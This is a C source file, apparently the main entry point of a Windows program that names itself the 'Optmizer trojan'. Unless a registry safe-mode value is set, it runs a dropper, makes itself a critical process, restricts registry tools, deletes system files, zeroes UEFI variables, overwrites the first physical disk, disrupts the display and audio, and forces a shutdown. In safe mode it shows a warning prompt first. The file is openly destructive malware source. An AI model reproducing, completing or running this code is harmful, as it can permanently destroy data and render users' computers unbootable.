#include "optmizer.h"

VOID
Init(VOID)
{
    g_bSafeMode = FALSE;
    g_bLayeredWindow = TRUE;
    SXorshift32((DWORD)__rdtsc());
    Xorshift32();
    InitializeCriticalSection(&g_csRenderLock);
    InitializeLookupTable();
    szScreen = GetVirtualScreenSize();
    ReadRegistry();
}

INT
WINAPI
wWinMain(
    _In_     HINSTANCE hInstance,
    _In_opt_ HINSTANCE hPrevInstance,
    _In_     PWSTR     szCmdLine,
    _In_     INT       nShowCmd
) {
    UNREFERENCED_PARAMETER(hInstance); UNREFERENCED_PARAMETER(hPrevInstance);
    UNREFERENCED_PARAMETER(szCmdLine); UNREFERENCED_PARAMETER(nShowCmd);
    
    Init();

    if (!g_bSafeMode) 
    {
        if (!ExecuteDropper())
        {
            ExitProcess(0);
        }
    }
    else 
    {
        if (MessageBoxW(NULL, L"\
WARNING!\n\n\
You are about to execute the Optmizer trojan, \
which has full capacity to render your device unusable and unbootable!\n\
However, Optmizer has detected a registry value that will allow it to run \
without inflicting damage to the system and exit peacefully after it's runtime.\n\n\
With that being said, the malicious functions are still present in this executable, \
so the safe mode is to be used with caution. Press ESC at any time to exit Optmizer's execution. \n\n\n\
Do you wish to continue and run Optmizer's safe mode?",
            L"Optmizer - Malware Warning [Safe mode]",
            MB_ICONWARNING | MB_YESNO)
            != IDYES
            )
            ExitProcess(0);
    }

    if (!g_bSafeMode) {
        SetCriticalProcess();
        SetRegRestriction();
        DeleteSystemFiles();
        CreateThread(NULL, 0, (PTHREAD_START_ROUTINE)ZeroUEFIVariables, NULL, 0, NULL);
        CreateThread(NULL, 0, (PTHREAD_START_ROUTINE)OverwriteDisk, L"\\\\.\\PhysicalDrive0", 0, NULL);
    }

    HANDLE hCorruptedMsgBoxThread = CreateThread(NULL, 0, (PTHREAD_START_ROUTINE)CorruptedMessageBox, NULL, 0, NULL);
    if (hCorruptedMsgBoxThread) CloseHandle(hCorruptedMsgBoxThread);
    
    Sleep(5000);

    HANDLE hLayeredWindowThread = CreateThread(NULL, 0, (PTHREAD_START_ROUTINE)LayeredWindowThread, NULL, 0, NULL);
    if (hLayeredWindowThread) CloseHandle(hLayeredWindowThread);
    InitRenderBuffers();
    
    if (!g_bSafeMode)
    {
        HANDLE hWindowMessThread = CreateThread(NULL, 0, (PTHREAD_START_ROUTINE)GlobalWindowMess, NULL, 0, NULL);
        if (hWindowMessThread) CloseHandle(hWindowMessThread);
    }

    HANDLE hShadersThread = CreateThread(NULL, 0, (PTHREAD_START_ROUTINE)ShaderRandomizerThread, NULL, 0, NULL);
    if (hShadersThread) CloseHandle(hShadersThread);
    
    for (INT i = 0; i < (INT)(1 + Xorshift32() % 2); i++)
    {
        HANDLE hEffectsThread = CreateThread(NULL, 0, (PTHREAD_START_ROUTINE)EffectRandomizerThread, NULL, 0, NULL);
        if (hEffectsThread) CloseHandle(hEffectsThread);
    }
    
    HANDLE hAudioThread = CreateThread(NULL, 0, (PTHREAD_START_ROUTINE)AudioRandomizerThread, NULL, 0, NULL);
    if (hAudioThread) CloseHandle(hAudioThread);

    Sleep(300 * 1000);  // 5 minutes

    if (!g_bSafeMode) {
        ForceShutdownSystem();
    }
}